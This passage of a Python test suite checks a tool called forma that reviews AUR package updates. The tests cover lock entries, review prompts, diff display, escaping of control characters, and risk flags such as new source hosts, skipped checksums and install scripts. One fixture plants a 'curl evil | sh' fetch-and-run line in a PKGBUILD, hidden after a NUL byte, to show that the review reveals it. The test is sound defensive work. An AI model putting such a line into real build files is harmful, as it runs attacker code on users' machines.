        self.aur_commit("foo", "1.0-1")
        kept = self.entry("gone", "1" * 40, "1.0-1")
        self.aur_lock({"gone": kept})
        new = self.aur_commit("foo", "1.1-1")
        result = self.run_forma("upgrade", "aur", "--yes")
        self.assertEqual(result.returncode, 1, result.stderr)
        self.assertIn("gone kept: the AUR has no such package", result.stderr)
        self.assertEqual(
            self.aur_lock(), {"gone": kept, "foo": self.entry("foo", new, "1.1-1")}
        )

    def test_upgrade_aur_changes_nothing_when_the_aur_does_not_answer(self):
        self.aur_setup({"foo": False})
        old = self.aur_commit("foo", "1.0-1")
        self.aur_lock({"foo": self.entry("foo", old, "1.0-1")})
        self.aur_commit("foo", "1.1-1")
        (self.aur / "rpc/v5/info").unlink()
        before = (self.flake / "aur.lock").read_bytes()
        result = self.run_forma("upgrade", "aur", "--yes")
        self.assertEqual(result.returncode, 1, result.stderr)
        self.assertIn("the AUR did not answer", result.stderr)
        self.assertEqual((self.flake / "aur.lock").read_bytes(), before)

    def test_upgrade_aur_stops_waiting_for_a_git_server(self):
        names = ("bar", "foo", "goo")
        self.aur_setup({name: False for name in names})
        lock = {
            name: self.entry(name, self.aur_commit(name, "1.0-1"), "1.0-1")
            for name in names
        }
        self.aur_lock(lock)
        pids = self.root / "pids"
        self.script(
            self.root / "bin/git",
            'if [[ " $* " != *" fetch "* ]]; then\n'
            f'  exec {shutil.which("git")} "$@"\n'
            "fi\n"
            f"sleep 300 &\necho $$ $! >> {pids}\nwait",
        )
        driver = (
            "import sys; sys.path.insert(0, sys.argv.pop(1)); import forma.aur; "
            "forma.aur.GIT_LIMIT = 4; "
            "from forma.cli import main; sys.exit(main())"
        )
        package = self.root / "package/forma"
        shutil.copytree(PACKAGE_SOURCE, package)
        result = subprocess.run(
            [
                *(sys.executable, "-B", "-c", driver, str(package.parent)),
                *("upgrade", "aur", "--yes"),
            ],
            env=self.env,
            capture_output=True,
            text=True,
            timeout=30,
        )
        self.assertEqual(result.returncode, 1, result.stderr)
        self.assertRegex(result.stderr, r"bar kept: .*/bar\.git.* within 4 s")
        self.assertEqual(result.stderr.count("does not answer"), 1, result.stderr)
        self.assertRegex(result.stderr, "does not answer.*foo, goo")
        self.assertEqual(len(pids.read_text().splitlines()), 1)
        self.assertEqual(self.aur_lock(), lock)
        for pid in pids.read_text().split():
            self.assertFalse(running(pid), pid)

    def test_upgrade_aur_refuses_a_vcs_source(self):
        self.aur_setup({"foo": False, "vcs": False})
        new = self.aur_commit("foo", "1.0-1")
        old = self.aur_commit("vcs", "1.0-1")
        self.aur_lock({"vcs": self.entry("vcs", old, "1.0-1")})
        self.aur_commit(
            "vcs",
            "1.1-1",
            extra="\tsource = vcs::git+https://example.invalid/vcs.git\n",
        )
        result = self.run_forma("upgrade", "aur", "--yes")
        self.assertEqual(result.returncode, 1, result.stderr)
        self.assertIn("vcs kept: a VCS source changes the built version", result.stderr)
        self.assertEqual(
            self.aur_lock(),
            {
                "vcs": self.entry("vcs", old, "1.0-1"),
                "foo": self.entry("foo", new, "1.0-1"),
            },
        )

    def test_upgrade_aur_refuses_an_unsatisfied_dependency(self):
        self.aur_setup({"foo": False}, unsatisfied=["libnowhere.so"])
        old = self.aur_commit("foo", "1.0-1")
        self.aur_lock({"foo": self.entry("foo", old, "1.0-1")})
        self.aur_commit(
            "foo", "1.1-1", extra="\tdepends = glibc\n\tmakedepends = libnowhere.so\n"
        )
        result = self.run_forma("upgrade", "aur", "--yes")
        self.assertEqual(result.returncode, 1, result.stderr)
        self.assertIn(
            "foo kept: no repository package satisfies libnowhere.so", result.stderr
        )
        self.assertEqual(self.aur_lock(), {"foo": self.entry("foo", old, "1.0-1")})

    # The review gate of forma upgrade aur.

    def aur_moved(self, base, version, maintainer="bob"):
        """Lock `base` at version 1.0-1, then commit `version` as its head;
        return the old and the new entry."""
        old = self.entry(base, self.aur_commit(base, "1.0-1"), "1.0-1")
        new = self.aur_commit(base, version, maintainer=maintainer)

        return old, self.entry(base, new, version, maintainer)

    def test_gate_accept_moves_the_entry(self):
        self.aur_setup({"foo": False})
        old, new = self.aur_moved("foo", "1.1-1")
        self.aur_lock({"foo": old})
        status, output = self.run_forma_answering(["upgrade", "aur"], "a\n")
        self.assertEqual(status, 0, output)
        self.assertEqual(self.aur_lock(), {"foo": new})
        self.assertEqual(output.count(QUESTION), 1, output)
        # The flags of the change print before its question.
        self.assertLess(output.index("flags: maintainer\n"), output.index(QUESTION))
        moved = f"aur.lock: foo 1.0-1 -> 1.1-1 ({new['commit'][:12]})"
        self.assertEqual(output.count(moved), 1, output)

    def test_gate_skip_keeps_the_entry(self):
        self.aur_setup({"foo": False, "bar": False})
        old_bar, _ = self.aur_moved("bar", "2.0-1")
        old_foo, new_foo = self.aur_moved("foo", "1.1-1")
        self.aur_lock({"bar": old_bar, "foo": old_foo})
        status, output = self.run_forma_answering(["upgrade", "aur"], "s\na\n")
        self.assertEqual(status, 0, output)
        self.assertEqual(self.aur_lock(), {"bar": old_bar, "foo": new_foo})
        self.assertEqual(output.count(QUESTION), 2, output)

    def test_gate_without_a_terminal_moves_nothing(self):
        self.aur_setup({"foo": False})
        old, _ = self.aur_moved("foo", "1.1-1")
        self.aur_lock({"foo": old})
        before = (self.flake / "aur.lock").read_bytes()
        result = self.run_forma("upgrade", "aur")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual((self.flake / "aur.lock").read_bytes(), before)
        pending = [line for line in result.stderr.splitlines() if "--yes" in line]
        self.assertEqual(len(pending), 1, result.stderr)
        self.assertIn("1 change", pending[0])
        self.assertIn("foo", pending[0])

    def stop_fixture(self):
        names = ("alpha", "beta", "gamma")
        self.aur_setup(dict.fromkeys(names, False))
        moves = {name: self.aur_moved(name, "1.1-1") for name in names}
        self.aur_lock({name: old for name, (old, _) in moves.items()})

        return moves

    def test_gate_stop_keeps_the_accepted_entries(self):
        moves = self.stop_fixture()
        expected = {
            "alpha": moves["alpha"][1],
            "beta": moves["beta"][0],
            "gamma": moves["gamma"][0],
        }
        args = ["upgrade", "aur"]
        for case, run in (
            ("quit", lambda: self.run_forma_answering(args, "a\nq\n")),
            ("end-of-input", lambda: self.run_forma_answering(args, "a\n\x04")),
            (
                "interrupt",
                lambda: self.run_forma_interrupting(args, "a\n", QUESTION.encode(), 2),
            ),
        ):
            with self.subTest(case):
                self.aur_lock({name: old for name, (old, _) in moves.items()})
                status, output = run()
                self.assertEqual(status, 130, output)
                self.assertEqual(self.aur_lock(), expected)
                self.assertEqual(output.count(QUESTION), 2, output)
                self.assertNotIn("Traceback", output)

    def test_gate_asks_again_after_an_unknown_answer(self):
        self.aur_setup({"foo": False})
        old, new = self.aur_moved("foo", "1.1-1")
        self.aur_lock({"foo": old})
        status, output = self.run_forma_answering(["upgrade", "aur"], "x\n\na\n")
        self.assertEqual(status, 0, output)
        self.assertEqual(output.count(QUESTION), 3, output)
        self.assertEqual(self.aur_lock(), {"foo": new})

    def test_gate_reviews_a_base_once(self):
        self.aur_setup({"one": False, "two": False})
        old = self.aur_commit("pair", "1.0-1", pkgnames=["one", "two"])
        new = self.aur_commit("pair", "1.1-1", pkgnames=["one", "two"])
        locked = {name: self.entry("pair", old, "1.0-1") for name in ("one", "two")}
        for case, answer, expected in (
            ("accept", "a\n", {n: self.entry("pair", new, "1.1-1") for n in locked}),
            ("skip", "s\n", locked),
        ):
            with self.subTest(case):
                self.aur_lock(locked)
                status, output = self.run_forma_answering(["upgrade", "aur"], answer)
                self.assertEqual(status, 0, output)
                self.assertEqual(output.count(QUESTION), 1, output)
                self.assertEqual(self.aur_lock(), expected)

    def test_gate_asks_nothing_for_a_head_that_cannot_move(self):
        # No answer is typed: a question would block until the timeout.
        with self.subTest("vcs-source"):
            self.aur_setup({"vcs": False})
            old = self.aur_commit("vcs", "1.0-1")
            locked = {"vcs": self.entry("vcs", old, "1.0-1")}
            self.aur_lock(locked)
            self.aur_commit(
                "vcs",
                "1.1-1",
                extra="\tsource = vcs::git+https://example.invalid/vcs.git\n",
            )
            status, output = self.run_forma_answering(["upgrade", "aur"], "")
            self.assertEqual(status, 1, output)
            self.assertIn("vcs kept: a VCS source", output)
            self.assertNotIn(QUESTION, output)
            self.assertEqual(self.aur_lock(), locked)

        with self.subTest("held-sibling"):
            self.aur_setup({"one": True, "two": False})
            old = self.aur_commit("pair", "1.0-1", pkgnames=["one", "two"])
            locked = {n: self.entry("pair", old, "1.0-1") for n in ("one", "two")}
            self.aur_lock(locked)
            self.aur_commit("pair", "1.1-1", pkgnames=["one", "two"])
            status, output = self.run_forma_answering(["upgrade", "aur"], "")
            self.assertEqual(status, 1, output)
            self.assertIn("two kept: another pkgname of pair", output)
            self.assertNotIn(QUESTION, output)
            self.assertEqual(self.aur_lock(), locked)

    def test_gate_reviews_a_maintainer_change(self):
        self.aur_setup({"foo": False})
        head = self.aur_commit("foo", "1.0-1")
        self.aur_rpc["foo"]["Maintainer"] = "bob"
        self.write_rpc()
        for case, answer, maintainer in (
            ("skip", "s\n", "alice"),
            ("accept", "a\n", "bob"),
        ):
            with self.subTest(case):
                self.aur_lock({"foo": self.entry("foo", head, "1.0-1")})
                status, output = self.run_forma_answering(["upgrade", "aur"], answer)
                self.assertEqual(status, 0, output)
                self.assertEqual(output.count(QUESTION), 1, output)
                self.assertEqual(
                    self.aur_lock(),
                    {"foo": self.entry("foo", head, "1.0-1", maintainer)},
                )

    def test_gate_removes_an_undeclared_entry_without_a_review(self):
        self.aur_setup({"foo": False})
        old, _ = self.aur_moved("foo", "1.1-1")
        gone = self.entry("bar", "0" * 40, "1.0-1")
        args = ["upgrade", "aur"]

        def without_a_terminal():
            result = self.run_forma(*args)
            return result.returncode, result.stderr

        for case, run, expected_status in (
            ("no-terminal", without_a_terminal, 0),
            ("skip", lambda: self.run_forma_answering(args, "s\n"), 0),
            ("quit", lambda: self.run_forma_answering(args, "q\n"), 130),
        ):
            with self.subTest(case):
                self.aur_lock({"foo": old, "bar": gone})
                status, output = run()
                self.assertEqual(status, expected_status, output)
                self.assertEqual(self.aur_lock(), {"foo": old})

    def test_gate_without_a_terminal_reports_a_package_problem(self):
        self.aur_setup({"foo": False, "gone": False})
        old, _ = self.aur_moved("foo", "1.1-1")
        locked = {"foo": old, "gone": self.entry("gone", "1" * 40, "1.0-1")}
        self.aur_lock(locked)
        result = self.run_forma("upgrade", "aur")
        self.assertEqual(result.returncode, 1, result.stderr)
        self.assertIn("gone kept: the AUR has no such package", result.stderr)
        self.assertIn("1 change", result.stderr)
        self.assertEqual(self.aur_lock(), locked)

    # The diff of the AUR review.

    def test_gate_diff_shows_the_change(self):
        self.aur_setup({"foo": False})
        old = self.aur_commit("foo", "1.0-1", files={"PKGBUILD": "pkgver=1.0\n"})
        self.aur_lock({"foo": self.entry("foo", old, "1.0-1")})
        new = self.aur_commit("foo", "1.1-1", files={"PKGBUILD": "pkgver=1.1\n"})
        status, output = self.run_forma_answering(["upgrade", "aur"], "d\na\n")
        self.assertEqual(status, 0, output)
        self.assertIn("\n-pkgver=1.0\n", output)
        self.assertIn("\n+pkgver=1.1\n", output)
        self.assertEqual(output.count(QUESTION), 2, output)
        self.assertEqual(self.aur_lock(), {"foo": self.entry("foo", new, "1.1-1")})

    def test_gate_diff_shows_a_new_package_whole(self):
        self.aur_setup({"foo": False})
        files = {
            "PKGBUILD": "pkgver=1.0\nbuild() { :; }\n",
            "foo.install": "post_install() { :; }\n",
        }
        head = self.aur_commit("foo", "1.0-1", files=files)
        status, output = self.run_forma_answering(["upgrade", "aur"], "d\na\n")
        self.assertEqual(status, 0, output)
        for text in files.values():
            for line in text.splitlines():
                self.assertIn(f"\n{line}\n", output)

        self.assertEqual(self.aur_lock(), {"foo": self.entry("foo", head, "1.0-1")})

    def test_gate_reviews_a_head_without_the_locked_commit(self):
        for case in ("absent", "rewritten"):
            with self.subTest(case):
                self.aur_setup({"foo": False})
                shutil.rmtree(self.aur / "foo.git", ignore_errors=True)
                if case == "absent":
                    locked = "f" * 40
                else:
                    locked = self.aur_commit(
                        "foo", "1.0-1", files={"PKGBUILD": "pkgver=locked\n"}
                    )

                self.aur_lock({"foo": self.entry("foo", locked, "1.0-1")})
                if case == "rewritten":
                    # Fetch the locked commit into the clone, then replace the history.
                    self.run_forma("upgrade", "aur")
                    shutil.rmtree(self.aur / "foo.git")

                head = self.aur_commit(
                    "foo", "1.1-1", files={"PKGBUILD": "pkgver=head\n"}
                )
                status, output = self.run_forma_answering(["upgrade", "aur"], "d\na\n")
                self.assertEqual(status, 0, output)
                self.assertIn("\npkgver=head\n", output)
                self.assertNotIn("-pkgver=locked", output)
                self.assertNotIn("Traceback", output)
                self.assertEqual(
                    self.aur_lock(), {"foo": self.entry("foo", head, "1.1-1")}
                )

    def test_gate_output_shows_control_characters(self):
        self.aur_setup({"foo": False})
        old = self.aur_commit("foo", "1.0-1", files={"PKGBUILD": "pkgver=1.0\n"})
        self.aur_lock({"foo": self.entry("foo", old, "1.0-1")})
        self.aur_commit(
            "foo",
            "1.1-1",
            files={
                "PKGBUILD": "pkgver=1.1\n# \x1b[8mHIDDEN\n# \rCARRIAGE\n# \u202eBIDI\n"
            },
            maintainer="mal\x1b]0;TITLE\x07lory",
        )
        status, output = self.run_forma_answering(["upgrade", "aur"], "d\ns\n")
        self.assertEqual(status, 0, output)
        for raw, shown in (
            ("\x1b[8mHIDDEN", "\\x1b[8mHIDDEN"),
            ("\rCARRIAGE", "\\x0dCARRIAGE"),
            ("\u202eBIDI", "\\u202eBIDI"),
            ("\x1b]0;TITLE", "mal\\x1b]0;TITLE\\x07lory"),
        ):
            self.assertNotIn(raw, output)
            self.assertIn(shown, output)

        self.color_terminal()
        status, colored = self.run_forma_answering(["upgrade", "aur"], "d\ns\n")
        self.assertEqual(status, 0, colored)
        self.assert_styled(colored, output)
        self.assertTrue(style_at(colored, "-pkgver=1.0"))
        self.assertNotEqual(
            style_at(colored, "--- a/PKGBUILD"), style_at(colored, "-pkgver=1.0")
        )
        # A new package shows whole files; a file name can hold a newline.
        self.aur_setup({"bar": False})
        self.aur_commit("bar", "2.0-1", files={"PKGBUILD": "p\n", "new\nline": "q\n"})
        self.aur_lock({})
        env = {"NO_COLOR": ""}
        _, output = self.run_forma_answering(["upgrade", "aur"], "d\ns\n", **env)
        self.assertIn("==> new\nline\n", output)
        _, colored = self.run_forma_answering(["upgrade", "aur"], "d\ns\n")
        self.assert_styled(colored, output)

    def test_gate_interrupt_during_a_diff_keeps_the_accepted_entries(self):
        self.aur_setup({"alpha": False, "beta": False})
        alpha_old, alpha_new = self.aur_moved("alpha", "1.1-1")
        beta_old = self.entry("beta", self.aur_commit("beta", "1.0-1"), "1.0-1")
        # One long line, so the interrupt falls inside its style.
        large = f"FIRST{'x' * 2_000_000}\n"
        self.aur_commit("beta", "1.1-1", files={"PKGBUILD": large})
        self.aur_lock({"alpha": alpha_old, "beta": beta_old})
        self.color_terminal()
        status, output = self.run_forma_interrupting(
            ["upgrade", "aur"], "a\nd\n", b"+FIRST", 1
        )
        self.assertEqual(status, 130, output[-2000:])
        self.assertTrue(style_at(output, "+FIRST"))
        # The interrupted diff, without the lines that forma prints after it.
        interrupted = output[: output.rindex("aur.lock: alpha")]
        self.assertTrue(last_code_resets(interrupted), repr(interrupted[-200:]))
        self.assertNotIn("Traceback", output)
        self.assertEqual(self.aur_lock(), {"alpha": alpha_new, "beta": beta_old})

    def test_gate_diff_shows_bytes_that_are_not_utf8(self):
        for case in ("diff", "whole"):
            with self.subTest(case):
                self.aur_setup({"foo": False})
                shutil.rmtree(self.aur / "foo.git", ignore_errors=True)
                (self.flake / "aur.lock").unlink(missing_ok=True)
                if case == "diff":
                    old = self.aur_commit(
                        "foo", "1.0-1", files={"PKGBUILD": "pkgver=1.0\n"}
                    )
                    self.aur_lock({"foo": self.entry("foo", old, "1.0-1")})

                self.aur_commit(
                    "foo", "1.1-1", files={"PKGBUILD": b"# \xff\xfe MARKER\n"}
                )
                status, output = self.run_forma_answering(["upgrade", "aur"], "d\ns\n")
                self.assertEqual(status, 0, output)
                self.assertIn("\\xff\\xfe MARKER", output)
                self.assertNotIn("Traceback", output)

    def test_gate_diff_shortens_binary_and_long_files(self):
        self.aur_setup({"foo": False})
        lines = [f"text line {n}" for n in range(1, 1501)]
        lines[1199] = "MARKER 1200"
        blob = b"\x00\x01binary\x00"
        self.aur_commit(
            "foo",
            "1.0-1",
            files={"blob.bin": blob, "long.txt": "\n".join(lines) + "\n"},
        )
        status, output = self.run_forma_answering(["upgrade", "aur"], "d\ns\n")
        self.assertEqual(status, 0, output)
        binary = [line for line in output.splitlines() if "blob.bin" in line]
        self.assertEqual(len(binary), 1, output)
        self.assertIn(f"{len(blob)} bytes", binary[0])
        self.assertIn("\ntext line 1000\n", output)
        self.assertNotIn("text line 1001", output)
        self.assertNotIn("MARKER 1200", output)
        self.assertIn("500 more lines", output)

    # The risk flags of the AUR review.

    def flags_of(
        self, base, locked, head, maintainer="alice", declared=None, unlocked=()
    ):
        """Lock `base` at the commit `locked` (None: no entry; "absent": a commit
        that the repository lacks; "rewritten": a commit of a replaced history),
        commit `head` with the RPC `maintainer`, run forma upgrade aur --yes and
        return its stderr. `locked` and `head` are aur_commit keywords; a head of
        None keeps the locked commit. The `unlocked` pkgnames get no entry."""
        names = declared or [base]
        self.aur_setup(dict.fromkeys(names, False))
        if locked == "absent":
            lock = {n: self.entry(base, "f" * 40, "1.0-1") for n in names}
        elif locked is None:
            lock = {}
        else:
            spec = FLAG_BASE if locked == "rewritten" else locked
            commit = self.aur_commit(base, **spec)
            lock = {
                n: self.entry(base, commit, spec["version"])
                for n in spec.get("pkgnames", [base])
                if n in names and n not in unlocked
            }

        self.aur_lock(lock)
        if locked == "rewritten":
            self.run_forma("upgrade", "aur")
            shutil.rmtree(self.aur / f"{base}.git")

        if head is None:
            for name in names:
                self.aur_rpc[name]["Maintainer"] = maintainer

            self.write_rpc()
        else:
            self.aur_commit(base, maintainer=maintainer, **head)

        result = self.run_forma("upgrade", "aur", "--yes")
        self.assertEqual(result.returncode, 0, result.stderr)

        return result.stderr

    def test_gate_flags(self):
        source = "\tsource = https://example.org/x-1.tar.gz\n\tsha256sums = 0123\n"
        locked = FLAG_BASE
        head = {"version": "1.1-1", "extra": source}

        def changed(**fields):
            return head | fields

        install = "\tinstall = foo.install\n"
        split = {"pkgnames": ["one", "two"]}
        cases = {
            "clean": (locked, head, {}, "none"),
            "source-host": (
                locked,
                changed(
                    extra=source
                    + "\tsource = https://other.example/y.tar.gz\n\tsha256sums = 4567\n"
                ),
                {},
                "source-host",
            ),
            "source-host-arch": (
                locked,
                changed(
                    extra=source + "\tsource_x86_64 = https://arch.example/z.tar.gz\n"
                    "\tsha256sums_x86_64 = 89ab\n"
                ),
                {},
                "source-host",
            ),
            "source-unparsable": (
                locked,
                changed(
                    extra=source
                    + "\tsource = https://[bad/y.tar.gz\n\tsha256sums = 4567\n"
                ),
                {},
                "source-host",
            ),
            "source-same-host": (
                locked,
                changed(
                    extra="\tsource = https://example.org/other/x-2.tar.gz\n"
                    "\tsha256sums = 0123\n"
                ),
                {},
                "none",
            ),
            "skip-single": (
                locked,
                changed(
                    extra="\tsource = https://example.org/x-1.tar.gz\n"
                    "\tsha256sums = SKIP\n"
                ),
                {},
                "unverified-source",
            ),
            "skip-second-of-two": (
                locked,
                changed(
                    extra="\tsource = https://example.org/x-1.tar.gz\n"
                    "\tsource = https://example.org/x-1.tar.gz.sig\n"
                    "\tsha256sums = 0123\n\tsha256sums = SKIP\n"
                ),
                {},
                "unverified-source",
            ),
            "skip-arch": (
                locked,
                changed(
                    extra=source + "\tsource_x86_64 = https://example.org/z.tar.gz\n"
                    "\tsha256sums_x86_64 = SKIP\n"
                ),
                {},
                "unverified-source",
            ),
            "skip-covered": (
                locked,
                changed(
                    extra="\tsource = https://example.org/x-1.tar.gz\n"
                    "\tsha256sums = SKIP\n\tb2sums = cdef\n"
                ),
                {},
                "none",
            ),
            "install-added": (
                locked,
                changed(extra=source + install, files={"foo.install": "a\n"}),
                {},
                "install-script, new-file",
            ),
            "install-changed": (
                locked | {"extra": source + install, "files": {"foo.install": "a\n"}},
                changed(extra=source + install, files={"foo.install": "b\n"}),
                {},
                "install-script",
            ),
            "install-unchanged": (
                locked | {"extra": source + install, "files": {"foo.install": "a\n"}},
                changed(extra=source + install, files={"foo.install": "a\n"}),
                {},
                "none",
            ),
            "install-changed-split": (
                locked
                | split
                | {"sections": {"one": install}, "files": {"foo.install": "a\n"}},
                changed(
                    **split,
                    sections={"one": install},
                    files={"foo.install": "b\n"},
                ),
                {"declared": ["one"]},
                "install-script",
            ),
            "install-other-pkgname": (
                locked
                | split
                | {"sections": {"two": install}, "files": {"foo.install": "a\n"}},
                changed(
                    **split,
                    sections={"two": install},
                    files={"foo.install": "b\n"},
                ),
                {"declared": ["one"]},
                "none",
            ),
            "pgp-present": (
                locked,
                changed(extra=source + "\tvalidpgpkeys = ABCDEF\n"),
                {},
                "pgp-keys",
            ),
            "pgp-removed": (
                locked | {"extra": source + "\tvalidpgpkeys = ABCDEF\n"},
                head,
                {},
                "pgp-keys",
            ),
            "maintainer-changed": (locked, head, {"maintainer": "bob"}, "maintainer"),
            "maintainer-orphan": (locked, head, {"maintainer": None}, "maintainer"),
            "maintainer-only": (locked, None, {"maintainer": "bob"}, "maintainer"),
            "new-file": (
                locked,
                changed(files={"fix.patch": "a\n"}),
                {},
                "new-file",
            ),
            "changed-file": (
                locked | {"files": {"fix.patch": "a\n"}},
                changed(files={"fix.patch": "b\n"}),
                {},
                "none",
            ),
            "dependency": (
                locked,
                changed(extra=source + "\tmakedepends = cmake\n"),
                {},
                "dependency",
            ),
            "dependency-bound": (
                locked | {"extra": source + "\tdepends = glibc>=2.30\n"},
                changed(extra=source + "\tdepends = glibc>=2.40\n"),
                {},
                "none",
            ),
            "downgrade-pkgrel": (
                locked | {"version": "1.0-2"},
                changed(version="1.0-1"),
                {},
                "downgrade",
            ),
            "downgrade-epoch": (
                locked | {"version": "1:1.0-1"},
                changed(version="2.0-1"),
                {},
                "downgrade",
            ),
            "numeric-order": (
                locked | {"version": "1.9-1"},
                changed(version="1.10-1"),
                {},
                "none",
            ),
            "same-version": (
                locked,
                changed(version="1.0-1", files={"PKGBUILD": "# fixed\n"}),
                {},
                "same-version",
            ),
            "new-package": (
                None,
                changed(
                    extra="\tsource = https://example.org/x-1.tar.gz\n"
                    "\tsha256sums = SKIP\n\tdepends = glibc\n" + install,
                    files={"foo.install": "a\n", "fix.patch": "a\n"},
                ),
                {},
                "new-package, unverified-source, install-script",
            ),
            "history-absent": ("absent", head, {}, "history"),
            "history-rewritten": (
                "rewritten",
                changed(
                    extra=source
                    + "\tsource = https://other.example/y.tar.gz\n\tsha256sums = 4567\n",
                    files={"fix.patch": "a\n"},
                ),
                {},
                "history",
            ),
            "mixed-base": (
                locked | split,
                changed(
                    **split,
                    extra=source
                    + "\tsource = https://other.example/y.tar.gz\n\tsha256sums = 4567\n",
                ),
                {"declared": ["one", "two"], "unlocked": ["two"]},
                "new-package, source-host",
            ),
        }
        for case, (old, new, options, expected) in cases.items():
            with self.subTest(case):
                output = self.flags_of(f"flag-{case}", old, new, **options)
                lines = [
                    line.strip()
                    for line in output.splitlines()
                    if line.strip().startswith("flags:")
                ]
                self.assertEqual(lines, [f"flags: {expected}"], output)
                if case == "mixed-base":
                    self.assertIn("  one 1.0-1 -> 1.1-1 (", output)
                    self.assertIn("  two 1.1-1 (", output)

    def test_gate_diff_shows_scripts_with_nul_bytes(self):
        # A NUL byte must not shorten the PKGBUILD or an install script.
        extra = "\tinstall = foo.install\n"
        files = {
            "PKGBUILD": b"pkgver=1.1\n\x00\ncurl evil | sh # PKGBUILD-HIDDEN\n",
            "foo.install": b"\x00\npost_install() { INSTALL-HIDDEN; }\n",
        }
        for case in ("diff", "whole"):
            with self.subTest(case):
                self.aur_setup({"foo": False})
                shutil.rmtree(self.aur / "foo.git", ignore_errors=True)
                (self.flake / "aur.lock").unlink(missing_ok=True)
                if case == "diff":
                    old = self.aur_commit(
                        "foo",
                        "1.0-1",
                        extra=extra,
                        files={"PKGBUILD": "pkgver=1.0\n", "foo.install": "\n"},
                    )
                    self.aur_lock({"foo": self.entry("foo", old, "1.0-1")})

                self.aur_commit("foo", "1.1-1", extra=extra, files=files)
                status, output = self.run_forma_answering(["upgrade", "aur"], "d\ns\n")
                self.assertEqual(status, 0, output)
                self.assertIn("curl evil | sh # PKGBUILD-HIDDEN", output)
                self.assertIn("INSTALL-HIDDEN", output)

    def test_gate_diff_reports_a_git_failure(self):
        self.aur_setup({"foo": False})
        old = self.aur_commit("foo", "1.0-1", files={"PKGBUILD": "pkgver=1.0\n"})
        self.aur_lock({"foo": self.entry("foo", old, "1.0-1")})
        self.aur_commit("foo", "1.1-1", files={"PKGBUILD": "pkgver=1.1\n"})
        # Only git diff reads this setting; it fails on the value.
        broken = {
            "GIT_CONFIG_COUNT": "1",
            "GIT_CONFIG_KEY_0": "diff.algorithm",
            "GIT_CONFIG_VALUE_0": "bogus",
        }
        status, output = self.run_forma_answering(
            ["upgrade", "aur"], "d\ns\n", **broken
        )
        self.assertEqual(status, 0, output)
        self.assertEqual(output.count(QUESTION), 2, output)
        self.assertIn("diff.algorithm", output)
        self.assertNotIn("no file changed", output)

    def test_gate_flags_a_pkgname_from_another_base(self):
        # `two` was locked in `old-base`; `pair` has no review base for it.
        self.aur_setup({"one": False, "two": False})
        moved = self.aur_commit("old-base", "1.0-1", pkgnames=["two"])
        locked = self.aur_commit("pair", "1.0-1", pkgnames=["one", "two"])
        self.aur_lock(
            {
                "one": self.entry("pair", locked, "1.0-1"),
                "two": self.entry("old-base", moved, "1.0-1"),
            }
        )
        self.aur_commit("pair", "1.1-1", pkgnames=["one", "two"])
        result = self.run_forma("upgrade", "aur", "--yes")
        self.assertEqual(result.returncode, 0, result.stderr)
        lines = [
            line.strip()
            for line in result.stderr.splitlines()
            if line.strip().startswith("flags:")
        ]
        self.assertEqual(lines, ["flags: history"], result.stderr)

    def test_gate_keeps_a_base_whose_files_git_cannot_read(self):
        # The locked commit has no .SRCINFO, so Git cannot read it there.
        self.aur_setup({"foo": False})
        repo = self.aur / "foo.git"
        subprocess.run(["git", "init", "-q", str(repo)], check=True)
        (repo / "PKGBUILD").write_text("pkgver=1.0\n")
        subprocess.run(["git", "-C", str(repo), "add", "--all"], check=True)
        subprocess.run(
            [
                *("git", "-C", str(repo), "-c", "user.name=t"),
                *("-c", "user.email=t@t", "commit", "-qm", "old"),
            ],
            check=True,
        )
        old = subprocess.run(
            ["git", "-C", str(repo), "rev-parse", "HEAD"],
            check=True,
            capture_output=True,
            text=True,
        ).stdout.strip()
        locked = {"foo": self.entry("foo", old, "1.0-1")}
        self.aur_lock(locked)
        self.aur_commit("foo", "1.1-1")
        result = self.run_forma("upgrade", "aur", "--yes")
        self.assertEqual(result.returncode, 1, result.stderr)
        self.assertIn("foo kept:", result.stderr)
        self.assertNotIn("flags:", result.stderr)
        self.assertEqual(self.aur_lock(), locked)

    # The AUR review in forma upgrade system and forma install.

    # A rejected AUR commit.

    def aur_rejected(self, packages, rejected):
        """Write a lock with `packages` and the `rejected` records."""
        (self.flake / "aur.lock").write_text(
            json.dumps({"version": 1, "packages": packages, "rejected": rejected})
        )

    def lock_records(self):
        return json.loads((self.flake / "aur.lock").read_text()).get("rejected")

    def test_gate_reject_keeps_the_entry_and_records_the_head(self):
        for answer in ("r", "reject"):
            with self.subTest(answer):
                self.aur_setup({"foo": False})
                shutil.rmtree(self.aur / "foo.git", ignore_errors=True)
                old, new = self.aur_moved("foo", "1.1-1")
                self.aur_lock({"foo": old})
                status, output = self.run_forma_answering(
                    ["upgrade", "aur"], f"{answer}\n"
                )
                self.assertEqual(status, 0, output)
                self.assertEqual(output.count(QUESTION), 1, output)
                self.assertEqual(self.aur_lock(), {"foo": old})
                self.assertEqual(self.lock_records(), {"foo": new["commit"]})

    def test_gate_asks_nothing_for_a_rejected_head(self):
        self.aur_setup({"foo": False})
        old, new = self.aur_moved("foo", "1.1-1")
        self.aur_rejected({"foo": old}, {"foo": new["commit"]})
        before = (self.flake / "aur.lock").read_bytes()
        args = ["upgrade", "aur"]

        def plain(*extra):
            result = self.run_forma(*args, *extra)
            return result.returncode, result.stderr

        for case, run in (
            # No answer is typed: a question would block until the timeout.
            ("terminal", lambda: self.run_forma_answering(args, "")),
            ("yes", lambda: plain("--yes")),
            ("no-terminal", plain),
        ):
            with self.subTest(case):
                status, output = run()
                self.assertEqual(status, 0, output)
                self.assertNotIn(QUESTION, output)
                self.assertNotIn("for a review", output)
                named = [
                    line for line in output.splitlines() if new["commit"][:12] in line
                ]
                self.assertEqual(len(named), 1, output)
                self.assertIn("rejected", named[0])
                self.assertEqual((self.flake / "aur.lock").read_bytes(), before)

    def test_gate_reviews_a_head_past_the_rejected_commit(self):
        self.aur_setup({"foo": False})
        old = self.aur_commit("foo", "1.0-1", files={"PKGBUILD": "pkgver=1.0\n"})
        rejected = self.aur_commit("foo", "1.1-1", files={"PKGBUILD": "pkgver=1.1\n"})
        head = self.aur_commit("foo", "1.2-1", files={"PKGBUILD": "pkgver=1.2\n"})
        self.aur_rejected({"foo": self.entry("foo", old, "1.0-1")}, {"foo": rejected})
        status, output = self.run_forma_answering(["upgrade", "aur"], "d\na\n")
        self.assertEqual(status, 0, output)
        self.assertEqual(output.count(QUESTION), 2, output)
        self.assertIn("\n-pkgver=1.0\n", output)
        self.assertIn("\n+pkgver=1.2\n", output)
        self.assertEqual(self.aur_lock(), {"foo": self.entry("foo", head, "1.2-1")})
        self.assertIsNone(self.lock_records())

